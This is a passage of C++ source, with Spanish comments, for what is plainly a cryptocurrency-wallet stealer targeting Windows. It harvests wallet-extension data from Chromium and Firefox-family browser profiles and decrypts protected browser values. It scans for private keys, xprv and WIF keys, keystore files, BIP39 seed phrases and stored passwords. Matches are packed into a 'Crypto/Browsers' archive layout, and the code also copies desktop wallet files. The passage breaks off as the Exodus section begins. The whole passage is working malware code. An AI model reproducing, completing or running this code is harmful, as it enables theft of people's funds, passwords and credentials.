    // ultimo intento directo aunque file_size fallara
    std::ifstream f2(path, std::ios::binary);
    if (f2) {
        std::string tmp((std::istreambuf_iterator<char>(f2)), std::istreambuf_iterator<char>());
        if (!tmp.empty()) {
            size_t n = tmp.size()>cap?cap:tmp.size();
            out.assign(tmp.begin(), tmp.begin()+n);
            return true;
        }
    }
    out.clear();
    return false;
}

// ---- regex manual: seeds / keys ----
static bool IsHex(char c){ return (c>='0'&&c<='9')||(c>='a'&&c<='f')||(c>='A'&&c<='F'); }
static bool IsB58(char c){
    if (c>='1'&&c<='9'&&c!='4') return true; // aprox: excluye 0 O I l mas abajo
    if (c=='0'||c=='O'||c=='I'||c=='l') return false;
    return (c>='A'&&c<='Z')||(c>='a'&&c<='z');
}
static bool IsB58Strict(char c){
    if (c=='0'||c=='O'||c=='I'||c=='l') return false;
    return (c>='1'&&c<='9')||(c>='A'&&c<='Z')||(c>='a'&&c<='z');
}
static void ScanBlob(CCtx& c, const std::string& blobIn, const std::string& tag,
                     const std::unordered_set<std::string>& bip) {
    if (blobIn.empty() || c.textHits >= kMaxTextHits) return;
    std::string blob = blobIn.size()>kScanMax ? blobIn.substr(0,kScanMax) : blobIn;
    size_t n = blob.size();

    // --- 0x privkeys ---
    for (size_t i=0;i+66<n && c.textHits<kMaxTextHits;i++) {
        if (blob[i]=='0' && (blob[i+1]=='x'||blob[i+1]=='X')) {
            bool ok=true;
            for (int k=0;k<64;k++) if (!IsHex(blob[i+2+k])) { ok=false; break; }
            if (ok) {
                // evita 0x0000... (relleno)
                int zeros=0;
                for (int k=0;k<64;k++) if (blob[i+2+k]=='0') zeros++;
                if (zeros<60)
                    AddTextHit(c,tag,"privkey","0x"+blob.substr(i+2,64)+" ["+tag+"]");
                i+=66;
            }
        }
    }
    // --- xprv ---
    for (size_t i=0;i+104<n && c.textHits<kMaxTextHits;i++) {
        if (blob[i]=='x'&&blob[i+1]=='p'&&blob[i+2]=='r'&&blob[i+3]=='v') {
            size_t j=i+4, cnt=0;
            while (j<n && cnt<112 && IsB58(blob[j])) { j++; cnt++; }
            if (cnt>=100 && cnt<=112)
                AddTextHit(c,tag,"privkey",blob.substr(i,j-i)+" ["+tag+"]");
            i=j;
        }
    }
    // --- WIF (5/K/L + 50/51 base58) ---
    for (size_t i=0;i+51<n && c.textHits<kMaxTextHits;i++) {
        char ch=blob[i];
        if (ch=='5'||ch=='K'||ch=='L') {
            bool ok51=true, ok52=true;
            for (int k=1;k<=51;k++){ if(i+k>=n||!IsB58Strict(blob[i+k])){ok51=false;ok52=false;break;} }
            if (ok51) {
                // 52 requiere un char mas
                if (i+52<n && IsB58Strict(blob[i+52]))
                    AddTextHit(c,tag,"privkey",blob.substr(i,52)+" ["+tag+" WIF]");
                else
                    AddTextHit(c,tag,"privkey",blob.substr(i,51)+" ["+tag+" WIF]");
                i+=52;
            } else {
                (void)ok52;
            }
        }
    }
    // --- keystore / UTC-- ---
    {
        size_t p=0;
        while (c.textHits<kMaxTextHits && (p=blob.find("UTC--",p))!=std::string::npos) {
            size_t e = blob.find(".json",p);
            std::string m = blob.substr(p, (e==std::string::npos?80:(e-p+5)>160?160:(e-p+5)));
            AddTextHit(c,tag,"keystore",CClean(m)+" ["+tag+"]");
            p+=5;
            if (p>n) break;
        }
        if (blob.find("\"cipher\"")!=std::string::npos && blob.find("ciphertext")!=std::string::npos && c.textHits<kMaxTextHits) {
            size_t pp = blob.find("ciphertext");
            std::string m = blob.substr(pp>40?pp-40:0, 160);
            AddTextHit(c,tag,"keystore","keystore cipher "+CClean(m)+" ["+tag+"]");
        }
    }
    // --- extension passwords (password|vault|session|refresh_token|api_password) ---
    {
        std::string low = CLower(blob);
        const char* kws[] = {"api_password","refresh_token","privatekey","mnemonic","keystore","\"vault\"","\"password\"","session"};
        for (auto kw : kws) {
            if (c.textHits>=kMaxTextHits) break;
            size_t p=0; int cnt=0;
            while (cnt<10 && (p=low.find(kw,p))!=std::string::npos) {
                size_t s = p>80?p-80:0;
                std::string m = blob.substr(s, 200);
                AddTextHit(c,tag,"ext-password",std::string(kw)+": "+CClean(m)+" ["+tag+"]");
                p+=strlen(kw); cnt++;
            }
        }
    }
    // --- BIP39 12/18/24 ---
    if (c.textHits < kMaxTextHits) {
        // tokeniza palabras a-z 3..9
        std::vector<std::string> words;
        words.reserve(8192);
        std::string cur;
        for (size_t i=0;i<=n && words.size()<20000;i++) {
            char ch = i<n?blob[i]:' ';
            if (ch>='A'&&ch<='Z') ch=(char)(ch+32);
            if (ch>='a'&&ch<='z') { cur+=ch; if(cur.size()>9){ /* corta */ } }
            else {
                if (cur.size()>=3 && cur.size()<=9) words.push_back(cur);
                cur.clear();
            }
        }
        if (words.size()>=12) {
            for (size_t i=0;i+12<=words.size() && c.textHits<kMaxTextHits;) {
                // prueba 24, 18, 12
                auto dictCount = [&](size_t s, size_t L)->int{
                    int k=0;
                    for(size_t j=0;j<L;j++) if(bip.count(words[s+j])) k++;
                    return k;
                };
                bool done=false;
                if (i+24<=words.size() && dictCount(i,24)>=19) {
                    std::string ph;
                    for(int k=0;k<24;k++){ if(k)ph+=' '; ph+=words[i+k]; }
                    AddTextHit(c,tag,"seed-regex",ph+" ["+tag+" 24w]");
                    i+=24; done=true;
                } else if (i+18<=words.size() && dictCount(i,18)>=14) {
                    std::string ph;
                    for(int k=0;k<18;k++){ if(k)ph+=' '; ph+=words[i+k]; }
                    AddTextHit(c,tag,"seed-regex",ph+" ["+tag+" 18w]");
                    i+=18; done=true;
                } else if (dictCount(i,12)>=8) {
                    std::string ph;
                    for(int k=0;k<12;k++){ if(k)ph+=' '; ph+=words[i+k]; }
                    AddTextHit(c,tag,"seed-regex",ph+" ["+tag+" 12w]");
                    i+=12; done=true;
                }
                if (!done) i++;
            }
        }
    }
}

// intenta desencriptar marcadores v10/v11/v20/v80 dentro del blob y devuelve texto extra
static std::string DecryptExtra(const std::string& blob, const CKeys& k) {
    std::string extra;
    if ((!k.has10 && !k.has20) || blob.size()<32) return extra;
    static const int lens[] = {48,64,96,128,192,256,384,512};
    size_t p=0;
    int tries=0;
    while (tries<8 && p+8<blob.size()) {
        size_t f = std::string::npos;
        size_t v10 = blob.find("v10",p), v11 = blob.find("v11",p),
               v20 = blob.find("v20",p), v80 = blob.find("v80",p);
        f=v10;
        if(v11!=std::string::npos&&(f==std::string::npos||v11<f))f=v11;
        if(v20!=std::string::npos&&(f==std::string::npos||v20<f))f=v20;
        if(v80!=std::string::npos&&(f==std::string::npos||v80<f))f=v80;
        if (f==std::string::npos) break;
        p=f+3;
        for (int L : lens) {
            if (f+L>blob.size()) continue;
            std::vector<uint8_t> b((uint8_t*)blob.data()+f,(uint8_t*)blob.data()+f+L);
            std::string dec;
            if (CDecVal(b,k,dec) && dec.size()>=4 && dec.size()<4096) {
                bool print=true;
                for(unsigned char ch:dec){ if(ch<0x20&&ch!='\n'&&ch!='\r'&&ch!='\t'){print=false;break;} }
                if(print){ extra+="\n"+dec; tries++; break; }
            }
        }
        if (extra.size()>8192) break;
    }
    return extra;
}

// ---- preferences JSON ----
static void WalkPrefs(const J& node, const std::string& path, const CKeys& k, CCtx& c, const std::string& tag) {
    if (c.textHits>=kMaxTextHits) return;
    if (node.t==6) {
        for (auto& kv : node.o) {
            std::string low = CLower(kv.first);
            const J& v = kv.second;
            std::string cur = path.empty()?kv.first:path+"."+kv.first;
            if (v.t==4) {
                bool want = low.find("password")!=std::string::npos||low.find("vault")!=std::string::npos||
                            low.find("wallet")!=std::string::npos||low.find("account")!=std::string::npos||
                            low.find("mnemonic")!=std::string::npos||low.find("seed")!=std::string::npos||
                            low.find("private")!=std::string::npos||low.find("api_password")!=std::string::npos;
                if (want && !v.s.empty() && v.s.size()<65536) {
                    std::string dec;
                    bool ok=false;
                    // intenta base64 -> decrypt
                    if (v.s.size()>20) {
                        std::vector<uint8_t> b = B64Decode(v.s);
                        if (b.size()>16) {
                            std::string d2;
                            if (CDecVal(b,k,d2)) { dec=d2; ok=true; }
                        }
                    }
                    if (!ok) {
                        std::vector<uint8_t> raw(v.s.begin(),v.s.end());
                        std::string d2;
                        if (CDecVal(raw,k,d2)) { dec=d2; ok=true; }
                    }
                    std::string prev = ok?dec:v.s;
                    if (prev.size()>256) prev.resize(256);
                    AddTextHit(c,tag,"ext-password",cur+"="+(ok?"[dec] ":"")+CClean(prev)+" ["+tag+"]");
                    if (!ok) ScanBlob(c,v.s,tag+":"+cur,BipSet());
                    else { ScanBlob(c,dec,tag+":"+cur,BipSet()); }
                } else if (v.s.size()>=32 && v.s.size()<262144) {
                    // escaneo ligero de strings largos aunque la clave no sea sensible
                    if (c.textHits<kMaxTextHits && (v.s.find("0x")==std::string::npos)) { /* skip */ }
                }
                if (v.s.size()>=24 && v.s.size()<kScanMax && (low.find("token")!=std::string::npos||v.s.find("0x")!=std::string::npos))
                    ScanBlob(c,v.s,tag+":"+cur,BipSet());
            } else {
                WalkPrefs(v,cur,k,c,tag);
            }
            if (c.textHits>=kMaxTextHits) return;
        }
    } else if (node.t==5) {
        for (auto& a : node.a) WalkPrefs(a,path,k,c,tag);
    }
}

// ---- procesa un perfil chromium para una wallet concreta ----
static void ProcessLesDir(const std::string& lesDir, const std::string& wallet,
                          const std::string& bname, const std::string& profName,
                          const std::vector<DWORD>& pids, const CKeys& k, CCtx& c,
                          const std::unordered_set<std::string>& bip) {
    std::error_code ec;
    fs::directory_iterator it(lesDir, ec);
    if (ec) return;
    std::vector<uint8_t> cat;
    cat.reserve(256*1024);
    for (auto& e : it) {
        if (cat.size()>=kMaxFile) break;
        std::error_code ec2;
        if (!e.is_regular_file(ec2)||ec2) continue;
        std::string fn = e.path().filename().string();
        std::string low = CLower(fn);
        std::string ext;
        try { ext = CLower(e.path().extension().string()); } catch(...){ ext.clear(); }
        bool want = (ext==".ldb"||ext==".log"||fn=="CURRENT"||low.rfind("manifest",0)==0);
        if (!want) continue;
        std::vector<uint8_t> b;
        if (!ReadSmart(e.path().string(), pids, b, kMaxFile)) continue;
        if (b.empty()) continue;
        if (cat.size()+b.size()>kMaxFile) {
            size_t room = kMaxFile-cat.size();
            cat.insert(cat.end(), b.begin(), b.begin()+room);
            break;
        } else {
            cat.insert(cat.end(), b.begin(), b.end());
            cat.push_back('\n');
        }
    }
    if (cat.empty()) return;
    std::string tag = wallet+" ["+bname+":"+profName+"]";
    std::string zip = "Crypto/Browsers/"+SafePart(wallet)+"/"+SafePart(bname)+"_"+SafePart(profName)+"_LES.ldb";
    std::vector<uint8_t> save = cat;
    AddFileHit(c, tag, "extension-ldb", zip, std::move(save));
    std::string s(cat.begin(), cat.end()>cat.begin()+ (ptrdiff_t)kScanMax?cat.begin()+kScanMax:cat.end());
    ScanBlob(c, s, tag, bip);
    std::string ex = DecryptExtra(s, k);
    if (!ex.empty()) ScanBlob(c, ex, tag+"[dec]", bip);
}
static void ProcessIdbDir(const std::string& prof, const std::string& extID, const std::string& wallet,
                          const std::string& bname, const std::string& profName,
                          const std::vector<DWORD>& pids, const CKeys& k, CCtx& c,
                          const std::unordered_set<std::string>& bip) {
    // path exacto por extID: nada generico, nada duplicado, nada mal etiquetado
    std::string dir = prof+"\\IndexedDB\\chrome-extension_"+extID+"_0.indexeddb.leveldb";
    if (!CIsDir(dir)) return;
    std::vector<uint8_t> cat;
    cat.reserve(256*1024);
    std::error_code ec3;
    fs::directory_iterator jt(dir, ec3);
    if (ec3) return;
    for (auto& f : jt) {
        if (cat.size()>=kMaxFile) break;
        std::error_code ec4;
        if (!f.is_regular_file(ec4)||ec4) continue;
        std::string fn = f.path().filename().string();
        std::string ext;
        try { ext = CLower(f.path().extension().string()); } catch(...){ ext.clear(); }
        if (!(ext==".ldb"||ext==".log"||fn=="CURRENT"||CLower(fn).rfind("manifest",0)==0)) continue;
        std::vector<uint8_t> b;
        if (!ReadSmart(f.path().string(), pids, b, kMaxFile)) continue;
        if (b.empty()) continue;
        if (cat.size()+b.size()>kMaxFile) break;
        cat.insert(cat.end(), b.begin(), b.end());
        cat.push_back('\n');
    }
    if (cat.empty()) return;
    std::string tag = wallet+" ["+bname+":"+profName+"]";
    std::string zip = "Crypto/Browsers/"+SafePart(wallet)+"/"+SafePart(bname)+"_"+SafePart(profName)+"_IDB.ldb";
    std::vector<uint8_t> save = cat;
    AddFileHit(c, tag, "extension-ldb", zip, std::move(save));
    std::string s(cat.begin(), cat.end()>cat.begin()+(ptrdiff_t)kScanMax?cat.begin()+kScanMax:cat.end());
    ScanBlob(c, s, tag, bip);
    std::string ex = DecryptExtra(s, k);
    if (!ex.empty()) ScanBlob(c, ex, tag+"[dec]", bip);
}

static void ProcessChromium(CCtx& c, const std::unordered_map<std::string,std::string>& wmap,
                            const std::unordered_set<std::string>& bip) {
    auto browsers = CDiscover();
    for (auto& kv : browsers) {
        const std::string& bname = kv.first;
        const std::string& base = kv.second;
        if (c.total>=kMaxTotal || c.o->hits.size()>900) break;
        CKeys k = CLoadKeys(base, bname);
        std::vector<DWORD> pids;
        TokenPids(DirToken(base), pids);
        auto profs = CProfiles(base);
        for (auto& prof : profs) {
            std::string profName;
            try { profName = fs::path(prof).filename().string(); } catch(...){ profName="Default"; }
            if (profName.empty()) profName="Default";
            // 1) enumera LES una sola vez y filtra por mapa (eficiente)
            std::string lesBase = prof+"\\Local Extension Settings";
            if (CIsDir(lesBase)) {
                std::error_code ec;
                fs::directory_iterator it(lesBase, ec);
                if (!ec) {
                    int done=0;
                    for (auto& e : it) {
                        if (c.total>=kMaxTotal) break;
                        if (done>=32) break;
                        std::error_code ec2;
                        if (!e.is_directory(ec2)||ec2) continue;
                        std::string id = CLower(e.path().filename().string());
                        auto f = wmap.find(id);
                        if (f==wmap.end()) continue;
                        ProcessLesDir(e.path().string(), f->second, bname, profName, pids, k, c, bip);
                        ProcessIdbDir(prof, id, f->second, bname, profName, pids, k, c, bip);
                        done++;
                    }
                }
            }
            // 1b) IndexedDB exacto por cada wallet (por si LES no existe pero IDB si)
            // (solo si LES no encontro nada para limitar IO)
            // 2) Local Storage/leveldb: escanea una vez
            {
                std::string ls = prof+"\\Local Storage\\leveldb";
                if (CIsDir(ls)) {
                    std::error_code ec;
                    fs::directory_iterator it(ls, ec);
                    int nf=0;
                    if (!ec) for (auto& e : it) {
                        if (c.total>=kMaxTotal||nf>=10) break;
                        std::error_code ec2;
                        if (!e.is_regular_file(ec2)||ec2) continue;
                        std::string ext;
                        try{ext=CLower(e.path().extension().string());}catch(...){ext.clear();}
                        if (!(ext==".ldb"||ext==".log")) continue;
                        std::vector<uint8_t> b;
                        if (!ReadSmart(e.path().string(),pids,b,kScanMax)) continue;
                        if (b.empty()) continue;
                        std::string s(b.begin(),b.end());
                        std::string low = CLower(s);
                        // busca extID o keywords
                        std::string hitWallet;
                        for (auto& w : wmap) {
                            if (low.find(w.first)!=std::string::npos){ hitWallet=w.second; break; }
                        }
                        bool kw = low.find("seed")!=std::string::npos||low.find("mnemonic")!=std::string::npos||
                                  low.find("privatekey")!=std::string::npos||low.find("keystore")!=std::string::npos||
                                  low.find("vault")!=std::string::npos||low.find("metamask")!=std::string::npos||
                                  low.find("phantom")!=std::string::npos;
                        if (!hitWallet.empty()||kw) {
                            std::string tag = (hitWallet.empty()?"LocalStorage":hitWallet)+" ["+bname+":"+profName+"]";
                            std::string zip = !hitWallet.empty()
                                ? "Crypto/Browsers/"+SafePart(hitWallet)+"/"+SafePart(bname)+"_"+SafePart(profName)+"_LS_"+SafePart(e.path().filename().string())
                                : "Crypto/Browsers/"+SafePart(bname)+"_"+SafePart(profName)+"/LS_"+SafePart(e.path().filename().string());
                            std::vector<uint8_t> save=b;
                            if (save.size()>kMaxFile) save.resize(kMaxFile);
                            AddFileHit(c,tag,"extension-ldb",zip,std::move(save));
                            ScanBlob(c,s,tag,bip);
                            std::string ex=DecryptExtra(s,k);
                            if(!ex.empty()) ScanBlob(c,ex,tag+"[dec]",bip);
                            nf++;
                        }
                    }
                }
            }
            // 3) Preferences / Secure Preferences
            for (const char* fn : {"Secure Preferences","Preferences"}) {
                std::string fp = prof+"\\"+fn;
                if (!CHasFile(fp)) continue;
                std::vector<uint8_t> b;
                if (!ReadSmart(fp,pids,b,kMaxFile)) continue;
                if (b.empty()) continue;
                std::string s(b.begin(), b.size()>8*1024*1024?b.begin()+8*1024*1024:b.end());
                J root;
                if (!JParse(s,root)) continue;
                std::string tag="Prefs ["+bname+":"+profName+"]";
                WalkPrefs(root,"",k,c,tag);
                if (c.textHits>=kMaxTextHits) break;
            }
            if (c.textHits>=kMaxTextHits && c.total>=32*1024*1024) break;
        }
    }
}

// ---- minidb dump ----
static std::string DumpSqlite(const std::string& path, const std::vector<DWORD>& pids) {
    MiniDb d;
    bool ok = d.open(path);
    std::vector<uint8_t> buf;
    if (!ok && !pids.empty() && ReadLockedFile(pids,path,buf)) ok = d.openMem(buf);
    if (!ok) return {};
    std::vector<std::vector<Cell>> rows;
    std::vector<std::string> tables;
    // lista tablas via sqlite_master
    if (!d.select("sqlite_master", {"name"}, rows)) return {};
    std::string out;
    int nt=0;
    for (auto& r : rows) {
        if (nt>=8 || out.size()>200*1024) break;
        std::string t;
        if (!r.empty() && r[0].k==3) t=r[0].t;
        if (t.empty()||t.rfind("sqlite_",0)==0) continue;
        std::vector<std::string> cols;
        if (!d.columns(t,cols)||cols.empty()) continue;
        if (cols.size()>16) cols.resize(16);
        std::vector<std::vector<Cell>> rr;
        if (!d.select(t,cols,rr)) continue;
        out+="["+t+"]\n";
        size_t lim = rr.size()>20?20:rr.size();
        for (size_t i=0;i<lim;i++){
            for(size_t j=0;j<cols.size()&&j<rr[i].size();j++){
                const Cell& cl=rr[i][j];
                std::string v;
                if(cl.k==3)v=cl.t; else if(cl.k==1)v=std::to_string(cl.i);
                else if(cl.k==4)v=std::string(cl.b.begin(),cl.b.begin()+(cl.b.size()>256?256:cl.b.size()));
                if(v.size()>256)v.resize(256);
                out+=cols[j]+"="+CClean(v)+" | ";
            }
            out+="\n";
            if(out.size()>200*1024)break;
        }
        nt++;
    }
    return out;
}

// ---- gecko ----
static std::vector<std::string> GeckoProfiles(const std::string& appBase) {
    std::vector<std::string> o;
    std::string pd = appBase+"\\Profiles";
    std::error_code ec;
    fs::directory_iterator it(pd, ec);
    if (!ec) for (auto& e : it) {
        std::error_code ec2;
        if(!e.is_directory(ec2)||ec2)continue;
        std::string p=e.path().string();
        if(CHasFile(p+"\\cookies.sqlite")||CHasFile(p+"\\logins.json")||CIsDir(p+"\\storage")||CIsDir(p+"\\browser-extension-data"))
            o.push_back(p);
    }
    // fallback: perfiles sueltos *.default*
    fs::directory_iterator it2(appBase, ec);
    if(!ec) for(auto& e:it2){
        std::error_code ec2;
        if(!e.is_directory(ec2)||ec2)continue;
        std::string n=e.path().filename().string();
        if(n.find(".default")!=std::string::npos){
            std::string p=e.path().string();
            if(CHasFile(p+"\\cookies.sqlite")||CHasFile(p+"\\logins.json")||CIsDir(p+"\\storage"))
                if(std::find(o.begin(),o.end(),p)==o.end())o.push_back(p);
        }
    }
    return o;
}
static bool SlugHit(const std::string& low, const char** slugs, size_t n) {
    for(size_t i=0;i<n;i++) if(low.find(slugs[i])!=std::string::npos) return true;
    return false;
}
// slug gecko -> nombre display de wallet (para carpeta Crypto/Browsers/<Wallet>/)
static std::string GeckoWalletName(const std::string& slug) {
    std::string l = CLower(slug);
    auto has = [&](const char* s){ return l.find(s)!=std::string::npos; };
    if (has("metamask")) return "MetaMask";
    if (has("phantom")) return "Phantom";
    if (has("trust")) return "TrustWallet";
    if (has("keplr")) return "Keplr";
    if (has("yoroi")) return "Yoroi";
    if (has("nami")) return "Nami";
    if (has("eternl")) return "Eternl";
    if (has("temple")) return "TempleTezos";
    if (has("tronlink")||has("tron")) return "TronLink";
    if (has("xverse")) return "XverseWallet";
    if (has("unisat")) return "UnisatWallet";
    if (has("tonkeeper")) return "Tonkeeper";
    if (has("leather")) return "Leather";
    if (has("rabby")) return "Rabby";
    if (has("cosmostation")) return "Cosmostation";
    if (has("terra")||has("station")) return "TerraStation";
    if (has("exodus")) return "ExodusWeb3";
    if (has("coinbase")) return "CoinbaseWallet";
    if (has("backpack")) return "BackpackSolana";
    if (has("solflare")) return "Solflare";
    return slug;
}
static void ProcessGecko(CCtx& c, const std::unordered_set<std::string>& bip) {
    std::string appdata = CEnv(L"APPDATA");
    if (appdata.empty()) return;
    const char* bases[] = {"Mozilla\\Firefox","Zen","Waterfox","Floorp","LibreWolf"};
    for (auto b : bases) {
        std::string ab = appdata+"\\"+b;
        if(!CIsDir(ab)) continue;
        auto profs = GeckoProfiles(ab);
        for (auto& prof : profs) {
            if (c.total>=kMaxTotal) break;
            std::string profName;
            try{profName=fs::path(prof).filename().string();}catch(...){profName="gecko";}
            std::vector<DWORD> pids; // gecko no usa CopyLocked con token especifico; vacio -> solo lectura directa
            // browser-extension-data/<slug>/storage.js
            std::string bed = prof+"\\browser-extension-data";
            if (CIsDir(bed)) {
                std::error_code ec;
                fs::directory_iterator it(bed,ec);
                if(!ec) for(auto& e:it){
                    if(c.total>=kMaxTotal)break;
                    std::error_code ec2;
                    if(!e.is_directory(ec2)||ec2)continue;
                    std::string slug=e.path().filename().string();
                    std::string low=CLower(slug);
                    if(!SlugHit(low,kGeckoSlugs,sizeof(kGeckoSlugs)/sizeof(kGeckoSlugs[0])))continue;
                    std::string js=e.path().string()+"\\storage.js";
                    if(CHasFile(js)){
                        std::vector<uint8_t> bb;
                        if(ReadSmart(js,pids,bb,kMaxFile)&&!bb.empty()){
                            std::string gw=GeckoWalletName(slug);
                            std::string tag=gw+" [gecko:"+profName+"]";
                            std::string zip="Crypto/Browsers/"+SafePart(gw)+"/gecko_"+SafePart(profName)+"_storage.js";
                            std::vector<uint8_t> save=bb;
                            AddFileHit(c,tag,"extension-ldb",zip,std::move(save));
                            std::string s(bb.begin(),bb.size()>kScanMax?bb.begin()+kScanMax:bb.end());
                            ScanBlob(c,s,tag,bip);
                        }
                    }
                    // idb dentro del slug
                    std::string idb=e.path().string()+"\\idb";
                    if(CIsDir(idb)){
                        std::error_code ec3;
                        fs::directory_iterator jt(idb,ec3);
                        int nf=0;
                        if(!ec3)for(auto& f:jt){
                            if(nf>=8||c.total>=kMaxTotal)break;
                            std::error_code ec4;
                            if(!f.is_regular_file(ec4)||ec4)continue;
                            std::string ext;
                            try{ext=CLower(f.path().extension().string());}catch(...){ext.clear();}
                            if(ext!=".sqlite")continue;
                            std::string dump=DumpSqlite(f.path().string(),pids);
                            std::string gw2=GeckoWalletName(slug);
                            std::string tag=gw2+" [gecko:"+profName+"]";
                            if(!dump.empty()){
                                std::vector<uint8_t> dd(dump.begin(),dump.end());
                                std::string zip="Crypto/Browsers/"+SafePart(gw2)+"/gecko_"+SafePart(profName)+"_idb.txt";
                                if(c.seen.count("F|"+zip))zip="Crypto/Browsers/"+SafePart(gw2)+"/gecko_"+SafePart(profName)+"_idb_"+std::to_string(nf)+".txt";
                                AddFileHit(c,tag,"extension-ldb",zip,std::move(dd));
                                ScanBlob(c,dump,tag,bip);
                            } else {
                                std::vector<uint8_t> bb;
                                if(ReadSmart(f.path().string(),pids,bb,kMaxFile)&&!bb.empty()){
                                    std::string zip="Crypto/Browsers/"+SafePart(gw2)+"/gecko_"+SafePart(profName)+"_idb.sqlite";
                                    std::vector<uint8_t> save=bb;
                                    AddFileHit(c,tag,"extension-ldb",zip,std::move(save));
                                    std::string s(bb.begin(),bb.size()>kScanMax?bb.begin()+kScanMax:bb.end());
                                    ScanBlob(c,s,tag,bip);
                                }
                            }
                            nf++;
                        }
                    }
                }
            }
            // storage/default/moz-extension+++... (desconocido uuid -> keyword match)
            std::string sd = prof+"\\storage\\default";
            if(CIsDir(sd)){
                std::error_code ec;
                fs::directory_iterator it(sd,ec);
                int nd=0;
                if(!ec)for(auto& e:it){
                    if(nd>=32||c.total>=kMaxTotal)break;
                    std::error_code ec2;
                    if(!e.is_directory(ec2)||ec2)continue;
                    std::string dn=e.path().filename().string();
                    if(CLower(dn).rfind("moz-extension",0)!=0)continue;
                    // junta storage.js + sqlite
                    std::vector<std::string> files;
                    std::error_code ec3;
                    fs::directory_iterator jt(e.path(),ec3);
                    if(ec3){nd++;continue;}
                    for(auto& f:jt){
                        std::error_code ec4;
                        bool isDir=false;
                        try{isDir=f.is_directory(ec4);}catch(...){isDir=false;}
                        if(!ec4&&isDir){
                            // idb/<hash>.sqlite
                            std::string sub=f.path().string();
                            std::error_code ec5;
                            fs::directory_iterator kt(sub,ec5);
                            if(!ec5)for(auto& g:kt){
                                std::error_code ec6;
                                if(!g.is_regular_file(ec6)||ec6)continue;
                                files.push_back(g.path().string());
                                if(files.size()>=16)break;
                            }
                        } else if(!ec4){
                            std::string fn=f.path().filename().string();
                            std::string low=CLower(fn);
                            std::string ext;
                            try{ext=CLower(f.path().extension().string());}catch(...){ext.clear();}
                            if(fn=="storage.js"||ext==".sqlite"||ext==".log"||ext==".ldb")
                                files.push_back(f.path().string());
                            if(files.size()>=16)break;
                        }
                    }
                    // lee y filtra por keywords
                    std::string acc;
                    std::vector<uint8_t> raw;
                    for(auto& fp:files){
                        std::vector<uint8_t> bb;
                        if(!ReadSmart(fp,pids,bb,kScanMax))continue;
                        if(bb.empty())continue;
                        raw.insert(raw.end(),bb.begin(),bb.end());
                        if(raw.size()>kScanMax)break;
                        acc.append((char*)bb.data(),bb.size());
                        acc+='\n';
                        if(acc.size()>kScanMax)break;
                    }
                    if(acc.empty()){nd++;continue;}
                    std::string low=CLower(acc);
                    bool hit=SlugHit(low,kGeckoSlugs,sizeof(kGeckoSlugs)/sizeof(kGeckoSlugs[0]))||
                             low.find("seed")!=std::string::npos||low.find("mnemonic")!=std::string::npos||
                             low.find("vault")!=std::string::npos||low.find("keystore")!=std::string::npos;
                    if(hit){
                        std::string tag="moz-extension [gecko:"+profName+"]";
                        std::string zip="Crypto/Browsers/Unknown/gecko_"+SafePart(profName)+"_"+std::to_string(nd)+".js";
                        std::vector<uint8_t> save(raw.begin(),raw.size()>kMaxFile?raw.begin()+kMaxFile:raw.end());
                        AddFileHit(c,tag,"extension-ldb",zip,std::move(save));
                        ScanBlob(c,acc,tag,bip);
                    }
                    nd++;
                }
            }
        }
    }
}

// ---- desktop ----
static std::string DesktopWalletTag(const std::string& zipRel) {
    const char* pfx = "Crypto/Desktop/";
    if (zipRel.rfind(pfx,0)==0) {
        size_t s = strlen(pfx);
        size_t e = zipRel.find('/',s);
        std::string app = (e==std::string::npos)?zipRel.substr(s):zipRel.substr(s,e-s);
        if (!app.empty()) return app+" [desktop]";
    }
    return zipRel;
}
static void AddDesktopFile(CCtx& c, const std::string& full, const std::string& zipRel,
                           const std::unordered_set<std::string>& bip) {
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if(ec||sz==0) return;
    std::string wallet = DesktopWalletTag(zipRel);
    std::vector<uint8_t> b;
    if ((uint64_t)sz > kMaxFile) {
        // archivo grande: trunca a 8MB en vez de saltar
        std::ifstream f(full, std::ios::binary);
        if (!f) return;
        b.resize(kMaxFile);
        f.read((char*)b.data(), (std::streamsize)kMaxFile);
        b.resize((size_t)f.gcount());
        if (b.empty()) return;
    } else {
        std::vector<DWORD> nop;
        if(!ReadSmart(full,nop,b,kMaxFile)||b.empty()) {
            // reintento con PIDs del proceso duenio (carpeta padre como token)
            std::vector<DWORD> pids;
            try {
                std::string parent = fs::path(full).parent_path().filename().string();
                if (!parent.empty()) TokenPids(CLower(parent), pids);
            } catch(...) {}
            if (pids.empty()) return;
            b.clear();
            if(!ReadSmart(full,pids,b,kMaxFile)||b.empty()) return;
        }
    }
    AddFileHit(c, wallet, "desktop-file", zipRel, std::move(b));
    // escanea primeros 256KB para seeds
    std::vector<uint8_t> b2;
    std::vector<DWORD> nop2;
    if(ReadSmart(full,nop2,b2,kScanMax)&&!b2.empty()){
        std::string s(b2.begin(),b2.end());
        ScanBlob(c,s,wallet,bip);
    }
}
static void AddDesktopDir(CCtx& c, const std::string& dir, const std::string& zipPrefix,
                          bool recursive, int maxFiles,
                          const std::unordered_set<std::string>& bip) {
    if(!CIsDir(dir)) return;
    std::error_code ec;
    int n=0;
    if(recursive){
        fs::recursive_directory_iterator it(dir,ec);
        if(ec)return;
        for(auto& e:it){
            if(n>=maxFiles||c.total>=kMaxTotal)break;
            std::error_code ec2;
            bool isReg=false;
            try{isReg=e.is_regular_file(ec2);}catch(...){isReg=false;}
            if(!isReg||ec2)continue;
            std::string fn;
            try{fn=e.path().filename().string();}catch(...){continue;}
            if(fn.empty()||fn[0]=='.')continue;
            std::error_code ec3;
            auto sz=fs::file_size(e.path(),ec3);
            if(ec3||sz==0)continue; // >8MB lo trunca AddDesktopFile
            AddDesktopFile(c,e.path().string(),zipPrefix+"/"+SafePart(fn),bip);
            n++;
        }
    } else {
        fs::directory_iterator it(dir,ec);
        if(ec)return;
        for(auto& e:it){
            if(n>=maxFiles||c.total>=kMaxTotal)break;
            std::error_code ec2;
            if(!e.is_regular_file(ec2)||ec2)continue;
            std::string fn;
            try{fn=e.path().filename().string();}catch(...){continue;}
            std::error_code ec3;
            auto sz=fs::file_size(e.path(),ec3);
            if(ec3||sz==0)continue; // >8MB lo trunca AddDesktopFile
            AddDesktopFile(c,e.path().string(),zipPrefix+"/"+SafePart(fn),bip);
            n++;
        }
    }
}
static void ProcessDesktop(CCtx& c, const std::unordered_set<std::string>& bip) {
    std::string appdata=CEnv(L"APPDATA"), local=CEnv(L"LOCALAPPDATA"), home=CEnv(L"USERPROFILE");
    auto file = [&](const std::string& full, const std::string& zip){
        if(full.empty())return;
        if(!CHasFile(full))return;
        AddDesktopFile(c,full,zip,bip);
    };
    // Exodus
